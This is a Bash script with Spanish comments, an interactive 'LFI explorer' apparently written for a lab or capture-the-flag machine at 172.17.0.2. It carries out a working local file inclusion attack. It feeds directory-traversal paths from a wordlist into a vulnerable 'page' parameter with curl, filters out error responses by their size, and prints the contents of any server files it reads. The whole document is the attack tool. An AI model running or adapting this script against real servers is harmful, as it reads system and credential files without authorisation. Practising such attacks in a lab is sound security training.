#!/bin/bash

DICCIONARIO="diccionario_final.txt"
TARGET="http://172.17.0.2/quantum/?page=../../../../"
SIZE_ERROR_1=1058
SIZE_ERROR_2=1236

# 1. Limpieza y extracción de directorios
# Usamos tr para quitar retornos de carro de Windows si existen
mapfile -t directorios < <(tr -d '\r' < "$DICCIONARIO" | rev | cut -d/ -f2- | rev | sort -u | sed 's/$/\//')

while true; do
    clear
    echo "===================================================="
    echo "       QUANTUM LFI EXPLORER (FIXED)                 "
    echo "===================================================="
    echo -e "ID\tCANT\tDIRECTORIO"
    echo "----------------------------------------------------"
    
    for i in "${!directorios[@]}"; do
        dir="${directorios[$i]}"
        # Contamos cuántas líneas CONTIENEN el directorio
        cant=$(grep -c "${dir}" "$DICCIONARIO")
        printf "[%d]\t(%d)\t%s\n" "$i" "$cant" "$dir"
    done
    
    echo "----------------------------------------------------"
    read -p "Selecciona un ID (o 'q'): " opcion

    [[ "$opcion" == "q" ]] && break

    if [[ "$opcion" =~ ^[0-9]+$ ]] && [ "$opcion" -lt "${#directorios[@]}" ]; then
        dir_elegido="${directorios[$opcion]}"
        
        clear
        echo "[*] Consultando carpeta: $dir_elegido"
        echo "----------------------------------------------------"

        # 2. Bucle de consulta directo
        # Leemos el diccionario y filtramos las líneas que tienen ese directorio
        while read -r ruta_completa; do
            # Limpiamos la ruta para la URL
            ruta_url=$(echo "$ruta_completa" | tr -d '\r' | sed 's|^/||')
            
            # Ejecutamos el CURL directamente
            # Usamos -i para ver si hay cabeceras si fuera necesario
            resp=$(curl -s "$TARGET$ruta_url")
            size=${#resp}

            if [ "$size" -ne "$SIZE_ERROR_1" ] && [ "$size" -ne "$SIZE_ERROR_2" ] && [ "$size" -gt 0 ]; then
                echo -e "\e[1;32m[+] ENCONTRADO: $ruta_completa ($size bytes)\e[0m"
                echo "----------------------------------------------------"
                echo "$resp"
                echo -e "----------------------------------------------------\n"
            else
                echo "[-] Probando: $ruta_completa (Sin resultados)"
            fi
        done < <(grep "${dir_elegido}" "$DICCIONARIO")
        
        echo -e "\n[*] Fin de la lista."
        read -p "Presiona ENTER para volver al menú..."
    fi
done
